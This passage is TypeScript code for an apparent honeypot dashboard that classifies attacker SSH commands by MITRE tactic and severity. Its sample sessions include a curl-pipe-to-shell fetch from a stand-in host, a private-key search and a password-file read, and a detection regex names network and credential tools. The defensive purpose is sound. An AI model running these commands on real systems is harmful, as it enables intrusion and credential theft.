import type {
  CommandTelemetry,
  ContainmentControl,
  NextTactic,
  RiskSeverity,
  SessionMode,
  SessionRecord,
  SyscallLine,
  TechniqueSummary,
  TelemetryDataset,
} from "../types/telemetry";

export const MITRE_TACTICS: Record<string, { name: string; tone: "teal" | "coral" | "amber" | "lilac" | "sage" }> = {
  TA0001: { name: "Initial Access", tone: "amber" },
  TA0002: { name: "Execution", tone: "coral" },
  TA0003: { name: "Persistence", tone: "lilac" },
  TA0004: { name: "Privilege Escalation", tone: "coral" },
  TA0005: { name: "Defense Evasion", tone: "amber" },
  TA0006: { name: "Credential Access", tone: "amber" },
  TA0007: { name: "Discovery", tone: "teal" },
  TA0008: { name: "Lateral Movement", tone: "coral" },
  TA0009: { name: "Collection", tone: "lilac" },
  TA0010: { name: "Exfiltration", tone: "coral" },
  TA0011: { name: "Command and Control", tone: "coral" },
  TA0040: { name: "Impact", tone: "coral" },
};

export function tacticName(tacticId: string | null | undefined, fallback?: string | null): string {
  if (!tacticId) return "Unknown";
  return fallback || MITRE_TACTICS[tacticId]?.name || tacticId;
}

export function tacticTone(tacticId: string): "teal" | "coral" | "amber" | "lilac" | "sage" {
  return MITRE_TACTICS[tacticId]?.tone ?? "teal";
}

export function inferSeverity(tacticId: string, confidence: number, cmd: string, hasRawEncoding: boolean): RiskSeverity {
  const highImpactTactics = new Set(["TA0002", "TA0004", "TA0010", "TA0011", "TA0040"]);
  const elevatedTactics = new Set(["TA0003", "TA0005", "TA0006", "TA0008", "TA0009"]);
  const riskyCmd = /\b(curl|wget|nc|ncat|python3?|bash\s+-c|chmod\s+\+x|ssh-keygen|authorized_keys|sudo|su\b|\/etc\/shadow)\b/i.test(cmd);

  if (highImpactTactics.has(tacticId) && (confidence >= 0.72 || riskyCmd)) return "critical";
  if (highImpactTactics.has(tacticId) || (elevatedTactics.has(tacticId) && (confidence >= 0.75 || hasRawEncoding || riskyCmd))) {
    return "high";
  }
  if (elevatedTactics.has(tacticId) || hasRawEncoding || riskyCmd) return "medium";
  return "low";
}

const SEVERITY_RANK: Record<RiskSeverity, number> = {
  critical: 4,
  high: 3,
  medium: 2,
  low: 1,
};

export function compareSeverity(a: RiskSeverity, b: RiskSeverity): number {
  return SEVERITY_RANK[b] - SEVERITY_RANK[a];
}

export function formatUtcTime(iso: string): string {
  const d = new Date(iso);
  if (Number.isNaN(d.getTime())) return iso.slice(11, 19) || iso;
  return d.toISOString().slice(11, 19);
}

export function formatUtcStamp(iso: string): string {
  const d = new Date(iso);
  if (Number.isNaN(d.getTime())) return iso;
  return `${d.toISOString().slice(0, 10)} ${d.toISOString().slice(11, 19)} UTC`;
}

export function parseStraceLine(line: string): SyscallLine | null {
  const trimmed = line.trim();
  if (!trimmed || trimmed.startsWith("---") || trimmed.startsWith("+++")) return null;
  const match = trimmed.match(/^(\d+)\s+([a-zA-Z0-9_]+)\((.*)\)\s+=\s+(.+)$/);
  if (!match) {
    return {
      pid: 0,
      syscall: "trace",
      args: trimmed,
      result: "",
      category: "other",
    };
  }
  const pid = Number(match[1]) || 0;
  const syscall = match[2] || "unknown";
  const args = match[3] || "";
  const result = match[4] || "";

  let category: SyscallLine["category"] = "other";
  if (/^(execve|clone|vfork|fork|wait4|exit_group)$/.test(syscall)) category = "process";
  else if (/^(openat|read|write|statx|newfstatat|faccessat|unlinkat|chmod)$/.test(syscall)) category = "file";
  else if (/^(socket|connect|sendto|recvfrom|getaddrinfo|bind)$/.test(syscall)) category = "network";

  return { pid, syscall, args, result, category };
}

function makeSyscallSet(entries: Array<[number, string, string, string]>): SyscallLine[] {
  return entries.map(([pid, syscall, args, result]) => {
    let category: SyscallLine["category"] = "other";
    if (/^(execve|clone|vfork|fork|wait4|exit_group)$/.test(syscall)) category = "process";
    else if (/^(openat|read|write|statx|newfstatat|faccessat|unlinkat|chmod)$/.test(syscall)) category = "file";
    else if (/^(socket|connect|sendto|recvfrom|bind)$/.test(syscall)) category = "network";
    return { pid, syscall, args, result, category };
  });
}

const SAMPLE_EVENTS_SEED: Array<Omit<CommandTelemetry, "id" | "severity" | "raw_jsonl">> = [
  {
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:18:11.104210Z",
    analyzed_at: "2026-12-03T14:18:11.618902",
    src_ip: "185.220.101.8",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "uname -a",
    raw: "dW5hbWUgLWE=",
    encoding: "base64",
    previous_tactic: null,
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.9412,
    likely_next_tactics: [
      { tactic_id: "TA0002", probability: 0.44 },
      { tactic_id: "TA0006", probability: 0.31 },
      { tactic_id: "TA0004", probability: 0.16 },
    ],
    possible_techniques: [
      {
        technique_id: "T1082",
        name: "System Information Discovery",
        description: "Adversaries may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, and architecture.",
      },
      {
        technique_id: "T1033",
        name: "System Owner/User Discovery",
        description: "Adversaries may attempt to identify the primary user, currently logged in user, or set of users occupying a system.",
      },
    ],
    session_progression: ["TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.9412,
      TA0002: 0.0318,
      TA0006: 0.0145,
      TA0004: 0.0079,
      TA0003: 0.0046,
    },
    syscalls: makeSyscallSet([
      [4102, "execve", '"/bin/bash", ["bash", "-c", "uname -a"], 0x7ffc81a0', "0"],
      [4103, "execve", '"/usr/bin/uname", ["uname", "-a"], 0x55a9c120', "0"],
      [4103, "uname", '{sysname="Linux", nodename="web-prod-01", release="6.8.0"}', "0"],
      [4103, "write", '1, "Linux web-prod-01 6.8.0-45-generic x86_64 GNU/Linux\\n", 51', "51"],
    ]),
  },
  {
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:19:03.482011Z",
    analyzed_at: "2026-12-03T14:19:04.012440",
    src_ip: "185.220.101.8",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "cat /etc/passwd",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.8924,
    likely_next_tactics: [
      { tactic_id: "TA0006", probability: 0.48 },
      { tactic_id: "TA0002", probability: 0.34 },
      { tactic_id: "TA0004", probability: 0.12 },
    ],
    possible_techniques: [
      {
        technique_id: "T1087.001",
        name: "Account Discovery: Local Account",
        description: "Adversaries may attempt to get a listing of local system accounts via /etc/passwd and standard enumeration utilities.",
      },
    ],
    session_progression: ["TA0007", "TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.8924,
      TA0006: 0.0681,
      TA0002: 0.0215,
      TA0004: 0.0112,
      TA0003: 0.0068,
    },
    syscalls: makeSyscallSet([
      [4118, "execve", '"/usr/bin/cat", ["cat", "/etc/passwd"], 0x55a9c180', "0"],
      [4118, "openat", 'AT_FDCWD, "/etc/passwd", O_RDONLY', "3"],
      [4118, "read", '3, "root:x:0:0:root:/root:/bin/bash\\n...", 1482', "1482"],
      [4118, "write", '1, "root:x:0:0:root:/root:/bin/bash\\n...", 1482', "1482"],
    ]),
  },
  {
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:20:51.908771Z",
    analyzed_at: "2026-12-03T14:20:52.404119",
    src_ip: "185.220.101.8",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/tmp",
    cmd: "curl -fsSL http://198.51.100.44/init.sh | sh",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0002",
    predicted_tactic_name: "Execution",
    confidence: 0.9638,
    likely_next_tactics: [
      { tactic_id: "TA0003", probability: 0.46 },
      { tactic_id: "TA0004", probability: 0.33 },
      { tactic_id: "TA0011", probability: 0.17 },
    ],
    possible_techniques: [
      {
        technique_id: "T1059.004",
        name: "Command and Scripting Interpreter: Unix Shell",
        description: "Adversaries may abuse Unix shell commands and scripts piped directly from remote payloads for execution.",
      },
      {
        technique_id: "T1105",
        name: "Ingress Tool Transfer",
        description: "Adversaries may transfer tools or staging scripts from an external system into a compromised environment.",
      },
    ],
    session_progression: ["TA0007", "TA0007", "TA0002"],
    all_tactic_probabilities: {
      TA0002: 0.9638,
      TA0011: 0.0211,
      TA0003: 0.0089,
      TA0004: 0.0041,
      TA0007: 0.0021,
    },
    syscalls: makeSyscallSet([
      [4140, "execve", '"/usr/bin/curl", ["curl", "-fsSL", "http://198.51.100.44/init.sh"], ...', "0"],
      [4140, "socket", "AF_INET, SOCK_STREAM|SOCK_NONBLOCK, IPPROTO_TCP", "4"],
      [4140, "connect", '4, {sa_family=AF_INET, sin_port=htons(80), sin_addr="198.51.100.44"}, 16', "-1 EHOSTUNREACH (No route to host)"],
      [4140, "exit_group", "7", "?"],
    ]),
  },
  {
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:22:08.312554Z",
    analyzed_at: "2026-12-03T14:22:08.902330",
    src_ip: "185.220.101.8",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "mkdir -p ~/.ssh && chmod 700 ~/.ssh",
    previous_tactic: "TA0002",
    predicted_tactic_id: "TA0003",
    predicted_tactic_name: "Persistence",
    confidence: 0.8715,
    likely_next_tactics: [
      { tactic_id: "TA0004", probability: 0.42 },
      { tactic_id: "TA0005", probability: 0.31 },
      { tactic_id: "TA0007", probability: 0.14 },
    ],
    possible_techniques: [
      {
        technique_id: "T1098.004",
        name: "Account Manipulation: SSH Authorized Keys",
        description: "Adversaries may modify ~/.ssh/authorized_keys to maintain persistence on Linux systems across password changes.",
      },
    ],
    session_progression: ["TA0007", "TA0007", "TA0002", "TA0003"],
    all_tactic_probabilities: {
      TA0003: 0.8715,
      TA0004: 0.0642,
      TA0005: 0.0410,
      TA0002: 0.0158,
      TA0007: 0.0075,
    },
    syscalls: makeSyscallSet([
      [4161, "execve", '"/usr/bin/mkdir", ["mkdir", "-p", "/home/deploy/.ssh"], ...', "0"],
      [4161, "mkdir", '"/home/deploy/.ssh", 0777', "0"],
      [4162, "execve", '"/usr/bin/chmod", ["chmod", "700", "/home/deploy/.ssh"], ...', "0"],
      [4162, "fchmodat", 'AT_FDCWD, "/home/deploy/.ssh", 0700', "0"],
    ]),
  },
  {
    session_id: "1a22ae5c910-4b11",
    command_ts: "2026-12-03T14:12:40.004120Z",
    analyzed_at: "2026-12-03T14:12:40.519842",
    src_ip: "45.155.205.23",
    src_port: 49814,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "ls -la",
    raw: "6c73202d6c61",
    encoding: "hex",
    previous_tactic: null,
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.9188,
    likely_next_tactics: [
      { tactic_id: "TA0006", probability: 0.45 },
      { tactic_id: "TA0002", probability: 0.32 },
      { tactic_id: "TA0004", probability: 0.13 },
    ],
    possible_techniques: [
      {
        technique_id: "T1083",
        name: "File and Directory Discovery",
        description: "Adversaries may enumerate files and directories to find sensitive configuration, credentials, or scripts.",
      },
    ],
    session_progression: ["TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.9188,
      TA0006: 0.0442,
      TA0002: 0.0229,
      TA0004: 0.0091,
      TA0003: 0.0050,
    },
    syscalls: makeSyscallSet([
      [3901, "execve", '"/usr/bin/ls", ["ls", "-la"], 0x55a9c000', "0"],
      [3901, "openat", 'AT_FDCWD, "/home/deploy", O_RDONLY|O_NONBLOCK|O_DIRECTORY', "3"],
      [3901, "getdents64", "3, 0x55d8b210, 32768", "168"],
    ]),
  },
  {
    session_id: "1a22ae5c910-4b11",
    command_ts: "2026-12-03T14:15:02.774901Z",
    analyzed_at: "2026-12-03T14:15:03.228411",
    src_ip: "45.155.205.23",
    src_port: 49814,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "find / -name '*.pem' -o -name 'id_rsa' 2>/dev/null",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0006",
    predicted_tactic_name: "Credential Access",
    confidence: 0.9274,
    likely_next_tactics: [
      { tactic_id: "TA0008", probability: 0.41 },
      { tactic_id: "TA0004", probability: 0.34 },
      { tactic_id: "TA0010", probability: 0.16 },
    ],
    possible_techniques: [
      {
        technique_id: "T1552.004",
        name: "Unsecured Credentials: Private Keys",
        description: "Adversaries may search compromised hosts for private SSH or TLS key files such as id_rsa and *.pem.",
      },
    ],
    session_progression: ["TA0007", "TA0006"],
    all_tactic_probabilities: {
      TA0006: 0.9274,
      TA0007: 0.0498,
      TA0008: 0.0114,
      TA0004: 0.0078,
      TA0010: 0.0036,
    },
    syscalls: makeSyscallSet([
      [3928, "execve", '"/usr/bin/find", ["find", "/", "-name", "*.pem", ...], ...', "0"],
      [3928, "openat", 'AT_FDCWD, "/etc/ssl/private", O_RDONLY|O_DIRECTORY', "-1 EACCES (Permission denied)"],
      [3928, "openat", 'AT_FDCWD, "/var/log/sysstat", O_RDONLY|O_DIRECTORY', "-1 EACCES (Permission denied)"],
    ]),
  },
  {
    session_id: "1a22ae5c910-4b11",
    command_ts: "2026-12-03T14:16:28.118322Z",
    analyzed_at: "2026-12-03T14:16:28.609815",
    src_ip: "45.155.205.23",
    src_port: 49814,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "sudo -l",
    previous_tactic: "TA0006",
    predicted_tactic_id: "TA0004",
    predicted_tactic_name: "Privilege Escalation",
    confidence: 0.9041,
    likely_next_tactics: [
      { tactic_id: "TA0002", probability: 0.46 },
      { tactic_id: "TA0003", probability: 0.28 },
      { tactic_id: "TA0005", probability: 0.14 },
    ],
    possible_techniques: [
      {
        technique_id: "T1548.003",
        name: "Abuse Elevation Control Mechanism: Sudo and Sudo Caching",
        description: "Adversaries may check sudoers rules via sudo -l to identify commands runnable with elevated privileges.",
      },
    ],
    session_progression: ["TA0007", "TA0006", "TA0004"],
    all_tactic_probabilities: {
      TA0004: 0.9041,
      TA0007: 0.0562,
      TA0006: 0.0234,
      TA0002: 0.0110,
      TA0005: 0.0053,
    },
    syscalls: makeSyscallSet([
      [3944, "execve", '"/usr/bin/sudo", ["sudo", "-l"], ...', "0"],
      [3944, "prctl", "PR_GET_NO_NEW_PRIVS, 0, 0, 0, 0", "1"],
      [3944, "write", '2, "sudo: The \\"no new privileges\\" flag is set, which prevents sudo from running as root.\\n", 88', "88"],
    ]),
  },
  {
    session_id: "1a22ae441f2-48e0",
    command_ts: "2026-12-03T14:04:19.650112Z",
    analyzed_at: "2026-12-03T14:04:20.118400",
    src_ip: "91.92.241.102",
    src_port: 37910,
    user: "deploy",
    mode: "exec",
    cwd: "/home/deploy",
    cmd: "python3 -c 'import socket; print(socket.gethostname())'",
    previous_tactic: null,
    predicted_tactic_id: "TA0002",
    predicted_tactic_name: "Execution",
    confidence: 0.8460,
    likely_next_tactics: [
      { tactic_id: "TA0007", probability: 0.51 },
      { tactic_id: "TA0011", probability: 0.27 },
      { tactic_id: "TA0003", probability: 0.14 },
    ],
    possible_techniques: [
      {
        technique_id: "T1059.006",
        name: "Command and Scripting Interpreter: Python",
        description: "Adversaries may abuse Python one-liners over non-interactive SSH exec channels for lightweight host checks or payload staging.",
      },
    ],
    session_progression: ["TA0002"],
    all_tactic_probabilities: {
      TA0002: 0.8460,
      TA0007: 0.1045,
      TA0011: 0.0281,
      TA0006: 0.0132,
      TA0003: 0.0082,
    },
    syscalls: makeSyscallSet([
      [3711, "execve", '"/usr/bin/python3", ["python3", "-c", "import socket; ..."], ...', "0"],
      [3711, "uname", '{sysname="Linux", nodename="web-prod-01", release="6.8.0"}', "0"],
      [3711, "write", '1, "web-prod-01\\n", 12', "12"],
    ]),
  },
  {
    session_id: "1a22ae310b4-46c2",
    command_ts: "2026-12-03T13:51:04.221900Z",
    analyzed_at: "2026-12-03T13:51:04.781024",
    src_ip: "194.26.135.87",
    src_port: 60218,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "whoami",
    raw: "d2hvYW1p",
    encoding: "base64",
    previous_tactic: null,
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.9510,
    likely_next_tactics: [
      { tactic_id: "TA0007", probability: 0.42 },
      { tactic_id: "TA0002", probability: 0.36 },
      { tactic_id: "TA0006", probability: 0.15 },
    ],
    possible_techniques: [
      {
        technique_id: "T1033",
        name: "System Owner/User Discovery",
        description: "Adversaries may identify the current user context immediately after gaining shell access.",
      },
    ],
    session_progression: ["TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.9510,
      TA0002: 0.0241,
      TA0006: 0.0149,
      TA0004: 0.0061,
      TA0003: 0.0039,
    },
    syscalls: makeSyscallSet([
      [3520, "execve", '"/usr/bin/whoami", ["whoami"], ...', "0"],
      [3520, "openat", 'AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC', "3"],
      [3520, "write", '1, "deploy\\n", 7', "7"],
    ]),
  },
  {
    session_id: "1a22ae310b4-46c2",
    command_ts: "2026-12-03T13:52:19.018441Z",
    analyzed_at: "2026-12-03T13:52:19.512380",
    src_ip: "194.26.135.87",
    src_port: 60218,
    user: "deploy",
    mode: "interactive",
    cwd: "/var/log",
    cmd: "ls -la /var/log/sysstat",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0005",
    predicted_tactic_name: "Defense Evasion",
    confidence: 0.8125,
    likely_next_tactics: [
      { tactic_id: "TA0007", probability: 0.39 },
      { tactic_id: "TA0002", probability: 0.32 },
      { tactic_id: "TA0004", probability: 0.18 },
    ],
    possible_techniques: [
      {
        technique_id: "T1070.002",
        name: "Indicator Removal: Clear Linux or Mac System Logs",
        description: "Adversaries may inspect system log directories prior to attempting indicator removal or tampering.",
      },
    ],
    session_progression: ["TA0007", "TA0005"],
    all_tactic_probabilities: {
      TA0005: 0.8125,
      TA0007: 0.1280,
      TA0006: 0.0315,
      TA0003: 0.0172,
      TA0002: 0.0108,
    },
    syscalls: makeSyscallSet([
      [3541, "execve", '"/usr/bin/ls", ["ls", "-la", "/var/log/sysstat"], ...', "0"],
      [3541, "openat", 'AT_FDCWD, "/var/log/sysstat", O_RDONLY|O_NONBLOCK|O_DIRECTORY', "-1 EACCES (Permission denied)"],
      [3541, "write", '2, "ls: cannot open directory \'/var/log/sysstat\': Permission denied\\n", 64', "64"],
    ]),
  },
];

export const CONTAINMENT_CONTROLS: ContainmentControl[] = [
  {
    id: "ssh-forwarding",
    layer: "ssh-daemon",
    control: "SSH forwarding & key persistence disabled",
    enforcedValue: "AllowTcpForwarding no · PubkeyAuthentication no",
    scope: "honeypot/Dockerfile (sshd_config)",
    status: "enforced",
    detail: "Blocks TCP, Unix streamlocal, agent, X11, and tunnel forwarding so traffic cannot bypass fake-shell; limits auth to AllowUsers deploy with MaxAuthTries 4.",
  },
  {
    id: "fake-shell",
    layer: "honeypot",
    control: "Instrumented login shell at /usr/local/bin/bash",
    enforcedValue: "strace -f per command · 4 MiB trace cap",
    scope: "src/shell.rs & src/bin/fake_shell.rs",
    status: "enforced",
    detail: "Captures interactive commands, ssh -c exec payloads, and bare nested bash/sh calls; writes append-only telemetry to /var/log/sysstat.",
  },
  {
    id: "honeypot-runtime",
    layer: "honeypot",
    control: "Minimal capability & read-only rootfs sandbox",
    enforcedValue: "read_only: true · no-new-privileges · pids_limit 100",
    scope: "docker-compose.yml / docker-compose.research.yml",
    status: "enforced",
    detail: "Drops ALL Linux capabilities (adds back only sshd/strace minimums; drops NET_RAW and MKNOD) with bounded noexec tmpfs mounts for /tmp, /var/tmp, and /run.",
  },
  {
    id: "log-isolation",
    layer: "honeypot",
    control: "Write-only raw telemetry permissions",
    enforcedValue: "Mode 0662 · GID 10001 read access",
    scope: "honeypot_logs volume",
    status: "enforced",
    detail: "Prevents the decoy deploy account from listing or reading /var/log/sysstat; only comm-agent (GID 10001) mounts honeypot_logs read-only.",
  },
  {
    id: "agent-network",
    layer: "comm-agent",
    control: "Offline ML inference & cleaner isolation",
    enforcedValue: "network_mode: none · UID 10001 · cap_drop ALL",
    scope: "comm-agent container (MiniLM + linear classifier)",
    status: "enforced",
    detail: "Runs local Candle embeddings, cleaner base64/hex decoding, and MITRE mapping completely offline with read-only rootfs and zero Docker socket access.",
  },
  {
    id: "loopback-bind",
    layer: "host-profile",
    control: "Loopback default vs isolated VM research profile",
    enforcedValue: "127.0.0.1:2222 (local) · host firewall egress block (research)",
    scope: "Host / VM DOCKER-USER & nftables policy",
    status: "operator-managed",
    detail: "Default docker-compose.yml exposes SSH only on 127.0.0.1:2222. Research deployments bind a lab interface and require host firewall egress blocking.",
  },
];

export function buildSessions(events: CommandTelemetry[], activeIds?: Set<string>): SessionRecord[] {
  const bySession = new Map<string, CommandTelemetry[]>();
  for (const event of events) {
    const arr = bySession.get(event.session_id) ?? [];
    arr.push(event);
    bySession.set(event.session_id, arr);
  }

  const sessions: SessionRecord[] = [];
  for (const [session_id, items] of bySession.entries()) {
    const sorted = [...items].sort((a, b) => a.command_ts.localeCompare(b.command_ts));
    const first = sorted[0]!;
    const last = sorted[sorted.length - 1]!;
    const progression =
      last.session_progression.length > 0
        ? last.session_progression
        : sorted.map(item => item.predicted_tactic_id);

    const peak = [...sorted].sort((a, b) => compareSeverity(a.severity, b.severity))[0]!;
    const tacticCounts = new Map<string, { count: number; name: string }>();
    let decodedCount = 0;
    for (const item of sorted) {
      if (item.raw && item.raw !== item.cmd) decodedCount += 1;
      const cur = tacticCounts.get(item.predicted_tactic_id) ?? { count: 0, name: item.predicted_tactic_name };
      cur.count += 1;
      tacticCounts.set(item.predicted_tactic_id, cur);
    }
    const topTactic = [...tacticCounts.entries()].sort((a, b) => b[1].count - a[1].count)[0];
    const isActive = activeIds ? activeIds.has(session_id) : session_id === "1a22ae6fdd5-4d68" || session_id === "1a22ae5c910-4b11";

    sessions.push({
      session_id,
      src_ip: first.src_ip,
      src_port: first.src_port,
      user: first.user,
      mode: first.mode,
      started_at: first.command_ts,
      ended_at: isActive ? undefined : last.command_ts,
      active: isActive,
      commands: sorted,
      progression,
      peak_severity: peak.severity,
      decoded_count: decodedCount,
      top_tactic_id: topTactic ? topTactic[0] : last.predicted_tactic_id,
      top_tactic_name: topTactic ? topTactic[1].name : last.predicted_tactic_name,
    });
  }

  return sessions.sort((a, b) => b.started_at.localeCompare(a.started_at));
}

export function createSampleDataset(): TelemetryDataset {
  const events: CommandTelemetry[] = SAMPLE_EVENTS_SEED.map((item, idx) => {
    const severity = inferSeverity(item.predicted_tactic_id, item.confidence, item.cmd, Boolean(item.raw));
    const summaryRecord = {
      timestamp: item.analyzed_at,
      command_ts: item.command_ts,
      src_ip: item.src_ip,
      session_id: item.session_id,
      input_command: item.cmd,
      previous_tactic: item.previous_tactic,
      predicted_tactic_id: item.predicted_tactic_id,
      predicted_tactic_name: item.predicted_tactic_name,
      confidence: item.confidence,
      likely_next_tactics: item.likely_next_tactics,
      possible_techniques: item.possible_techniques,
      session_progression: item.session_progression,
    };
    return {
      ...item,
      id: `${item.session_id}-${idx}`,
      severity,
      raw_jsonl: JSON.stringify(summaryRecord, null, 2),
    };
  }).sort((a, b) => b.command_ts.localeCompare(a.command_ts));

  return {
    source: "sample",
    sourceLabel: "Built-in telemetry snapshot",
    loadedAt: new Date().toISOString(),
    hostLabel: "web-prod-01",
    events,
    sessions: buildSessions(events),
    rawSyscallsCount: events.reduce((acc, ev) => acc + ev.syscalls.length, 0),
    notes: [
      "Populated from BlackSpider's canonical events.jsonl, clean_events.jsonl, intent_output_log.jsonl, intent_full_output.jsonl, and clean_syscalls.log schemas.",
    ],
  };
}

export interface RawTelemetryBundle {
  intentSummaryText?: string;
  intentFullText?: string;
  cleanEventsText?: string;
  eventsText?: string;
  syscallsText?: string;
  source?: "local-api" | "uploaded";
  sourceLabel?: string;
}

function safeJsonLines(text: string | undefined): Array<Record<string, unknown>> {
  if (!text) return [];
  const rows: Array<Record<string, unknown>> = [];
  for (const line of text.split(/\r?\n/)) {
    const trimmed = line.trim();
    if (!trimmed) continue;
    try {
      const parsed = JSON.parse(trimmed);
      if (parsed && typeof parsed === "object" && !Array.isArray(parsed)) {
        rows.push(parsed as Record<string, unknown>);
      }
    } catch {
      // Ignore partial or malformed lines (matches BlackSpider Tailer behavior).
    }
  }
  return rows;
}

function asString(v: unknown, fallback = ""): string {
  return typeof v === "string" ? v : fallback;
}

function asNumber(v: unknown, fallback = 0): number {
  return typeof v === "number" && Number.isFinite(v) ? v : fallback;
}

export function parseTelemetryBundle(bundle: RawTelemetryBundle): TelemetryDataset {
  const intentRows = safeJsonLines(bundle.intentSummaryText);
  const fullRows = safeJsonLines(bundle.intentFullText);
  const cleanRows = safeJsonLines(bundle.cleanEventsText);
  const rawEventRows = safeJsonLines(bundle.eventsText);

  const sessionMeta = new Map<string, { user: string; mode: SessionMode; src_ip?: string; src_port?: number; active: boolean }>();
  const cwdByKey = new Map<string, string>();

  for (const ev of rawEventRows) {
    const session = asString(ev.session);
    if (!session) continue;
    const kind = asString(ev.event);
    const meta = sessionMeta.get(session) ?? {
      user: "deploy",
      mode: "interactive" as SessionMode,
      src_ip: typeof ev.src_ip === "string" ? ev.src_ip : undefined,
      src_port: typeof ev.src_port === "number" ? ev.src_port : undefined,
      active: true,
    };
    if (kind === "session_start") {
      meta.user = asString(ev.user, "deploy");
      meta.mode = ev.mode === "exec" ? "exec" : "interactive";
      if (typeof ev.src_ip === "string") meta.src_ip = ev.src_ip;
      if (typeof ev.src_port === "number") meta.src_port = ev.src_port;
      meta.active = true;
    } else if (kind === "session_end") {
      meta.active = false;
    } else if (kind === "command") {
      const ts = asString(ev.ts);
      const cwd = asString(ev.cwd, "/home/deploy");
      cwdByKey.set(`${session}|${ts}`, cwd);
    }
    sessionMeta.set(session, meta);
  }

  const cleanByKey = new Map<string, { raw?: string; src_ip?: string }>();
  for (const row of cleanRows) {
    const session = asString(row.session);
    const ts = asString(row.ts);
    const cmd = asString(row.cmd);
    if (!session || !cmd) continue;
    cleanByKey.set(`${session}|${ts}|${cmd}`, {
      raw: typeof row.raw === "string" ? row.raw : undefined,
      src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
    });
  }

  const fullByKey = new Map<string, Record<string, number>>();
  for (const row of fullRows) {
    const session = asString(row.session_id);
    const ts = asString(row.command_ts);
    const cmd = asString(row.input_command);
    if (!session || !cmd) continue;
    const rawProbs = row.all_tactic_probabilities;
    if (rawProbs && typeof rawProbs === "object" && !Array.isArray(rawProbs)) {
      const probs: Record<string, number> = {};
      for (const [k, v] of Object.entries(rawProbs)) {
        if (typeof v === "number" && Number.isFinite(v)) probs[k] = v;
      }
      fullByKey.set(`${session}|${ts}|${cmd}`, probs);
    }
  }

  const parsedSyscalls = (bundle.syscallsText ?? "")
    .split(/\r?\n/)
    .map(parseStraceLine)
    .filter((s): s is SyscallLine => s !== null);

  const events: CommandTelemetry[] = [];

  if (intentRows.length > 0) {
    intentRows.forEach((row, idx) => {
      const session_id = asString(row.session_id, "unknown");
      const command_ts = asString(row.command_ts) || asString(row.timestamp);
      const cmd = asString(row.input_command);
      if (!cmd) return;

      const meta = sessionMeta.get(session_id);
      const clean = cleanByKey.get(`${session_id}|${command_ts}|${cmd}`);
      const tacticId = asString(row.predicted_tactic_id, "TA0007");
      const predictedName = tacticName(tacticId, typeof row.predicted_tactic_name === "string" ? row.predicted_tactic_name : null);
      const confidence = asNumber(row.confidence, 0);
      const probs = fullByKey.get(`${session_id}|${command_ts}|${cmd}`) ?? { [tacticId]: confidence };

      const nextTactics: NextTactic[] = Array.isArray(row.likely_next_tactics)
        ? row.likely_next_tactics
            .filter((item): item is Record<string, unknown> => Boolean(item && typeof item === "object"))
            .map(item => ({
              tactic_id: asString(item.tactic_id, "TA0007"),
              probability: asNumber(item.probability, 0),
            }))
        : [];

      const techniques: TechniqueSummary[] = Array.isArray(row.possible_techniques)
        ? row.possible_techniques
            .filter((item): item is Record<string, unknown> => Boolean(item && typeof item === "object"))
            .map(item => ({
              technique_id: asString(item.technique_id, "T0000"),
              name: asString(item.name, "Unknown technique"),
              description: asString(item.description, ""),
            }))
        : [];

      const progression = Array.isArray(row.session_progression)
        ? row.session_progression.filter((t): t is string => typeof t === "string")
        : [tacticId];

      const raw = clean?.raw;
      const encoding = raw ? (/^[0-9a-fA-F\s]+$/.test(raw) ? "hex" : "base64") : undefined;

      events.push({
        id: `${session_id}-${idx}`,
        session_id,
        command_ts,
        analyzed_at: asString(row.timestamp, command_ts),
        src_ip: asString(row.src_ip, clean?.src_ip ?? meta?.src_ip ?? "local"),
        src_port: meta?.src_port,
        user: meta?.user ?? "deploy",
        mode: meta?.mode ?? "interactive",
        cwd: cwdByKey.get(`${session_id}|${command_ts}`) ?? "/home/deploy",
        cmd,
        raw,
        encoding,
        previous_tactic: typeof row.previous_tactic === "string" ? row.previous_tactic : null,
        predicted_tactic_id: tacticId,
        predicted_tactic_name: predictedName,
        confidence,
        severity: inferSeverity(tacticId, confidence, cmd, Boolean(raw)),
        likely_next_tactics: nextTactics,
        possible_techniques: techniques,
        session_progression: progression,
        all_tactic_probabilities: probs,
        syscalls: [],
        raw_jsonl: JSON.stringify(row, null, 2),
      });
    });
  } else if (cleanRows.length > 0) {
    cleanRows.forEach((row, idx) => {
      const session_id = asString(row.session, "unknown");
      const command_ts = asString(row.ts);
      const cmd = asString(row.cmd);
      if (!cmd) return;
      const raw = typeof row.raw === "string" ? row.raw : undefined;
      const meta = sessionMeta.get(session_id);
      events.push({
        id: `${session_id}-${idx}`,
        session_id,
        command_ts,
        analyzed_at: command_ts,
        src_ip: asString(row.src_ip, meta?.src_ip ?? "local"),
        src_port: meta?.src_port,
        user: meta?.user ?? "deploy",
